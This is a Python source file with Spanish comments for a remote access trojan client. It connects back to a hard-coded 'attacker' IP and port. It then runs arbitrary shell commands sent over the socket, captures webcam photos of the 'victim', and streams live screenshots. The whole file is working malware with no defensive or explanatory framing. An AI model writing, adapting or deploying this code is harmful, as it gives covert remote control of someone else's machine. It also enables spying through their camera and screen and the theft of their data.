import socket
import subprocess
import os
import pyautogui
import io
import time

IP = "192.168.0.101"  # Cambia a la IP del atacante
PORT = 8080  

def send_screenshot(s):
    """ Captura y envía la pantalla en tiempo real """
    while True:
        screenshot = pyautogui.screenshot()
        img_bytes = io.BytesIO()
        screenshot.save(img_bytes, format="PNG")
        s.sendall(img_bytes.getvalue() + b"<END>")
        time.sleep(0.5)  # Ajusta la velocidad de envío

def take_photo():
    """ Captura una foto de la víctima con la webcam """
    try:
        import cv2
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        if ret:
            img_bytes = cv2.imencode(".jpg", frame)[1].tobytes()
            return img_bytes
        cam.release()
    except Exception as e:
        return str(e).encode()

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((IP, PORT))

    while True:
        command = s.recv(1024).decode("utf-8")

        if command == "exit":
            break
        elif command == "take_photo":
            s.send(take_photo() + b"<END>")
        elif command == "screenshot":
            screenshot = pyautogui.screenshot()
            img_bytes = io.BytesIO()
            screenshot.save(img_bytes, format="PNG")
            s.sendall(img_bytes.getvalue() + b"<END>")
        elif command == "live_screen":
            send_screenshot(s)
        else:
            output = subprocess.getoutput(command)
            s.send(output.encode() + b"\n")

    s.close()

main()
